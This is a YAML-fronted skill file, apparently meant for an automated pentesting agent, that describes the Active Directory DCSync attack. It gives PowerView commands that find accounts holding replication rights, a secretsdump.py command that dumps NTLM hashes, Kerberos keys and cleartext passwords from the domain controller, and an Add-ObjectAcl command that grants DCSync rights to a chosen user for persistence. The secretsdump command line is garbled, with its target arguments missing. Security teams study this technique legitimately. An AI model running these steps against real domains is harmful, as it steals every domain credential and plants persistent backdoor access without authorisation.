---
id: challenge-dcsync-283c36
name: DCSync
description: The DCSync permission implies having these permissions over the domain itself: DS-Replication-Get-Changes, Replicating Directory Changes All and Replicating Directory Changes In Filtered Set. Important Notes about DCSync: The DCSync attack simulates the behavior of a Domain Controller and asks other Domain Controllers to replicate information using the Directory Replication Service Remote Protocol (MS-DRSR). Because MS-DRSR is a valid and necessary function of Active Directory, it cannot be turned off or disabled. By default only Domain Admins, Enterprise Admins, Administrators, and Domain Con
category: misc
triggers: [dcsync, general, unknown]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-3fd67d86d5ad
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# DCSync

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-3fd67d86d5ad.json` (`TECH-3EF20B53C47F61D7`)
**Source validation:** `imported`

## When to use

- DCSync
- general
- Unknown

## Steps

### 1. Enumeration

Check who has these permissions using powerview:

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{($_.ObjectType -match 'replication-get') -or ($_.ActiveDirectoryRights -match 'GenericAll') -or ($_.ActiveDirectoryRights -match 'WriteDacl')}
```

### 2. Exploit Remotely

just-dc generates 3 files: one with the NTLM hashes one with the the Kerberos keys one with cleartext passwords from the NTDS for any accounts set with reversible encryption enabled. You can get users with reversible encryption with Get-DomainUser -Identity * | ? {$_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*'} |select samaccountname,useraccountcontrol

**Expected:** secretsdump.py -just-dc :@ -outputfile dcsync_hashes [-just-dc-user ] #To get only of that user [-pwd-last-set] #To see when each account's password was last changed [-history] #To dump password history, may be helpful for offline password cracking

### 3. Persistence

If you are a domain admin, you can grant this permissions to any user with the help of powerview: Then, you can check if the user was correctly assigned the 3 privileges looking for them in the output of (you should be able to see the names of the privileges inside the "ObjectType" field):

```bash
Add-ObjectAcl -TargetDistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -PrincipalSamAccountName username -Rights DCSync -Verbose
```

### 4. Persistence (command 2)

If you are a domain admin, you can grant this permissions to any user with the help of powerview: Then, you can check if the user was correctly assigned the 3 privileges looking for them in the output of (you should be able to see the names of the privileges inside the "ObjectType" field):

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{$_.IdentityReference -match "student114"}
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
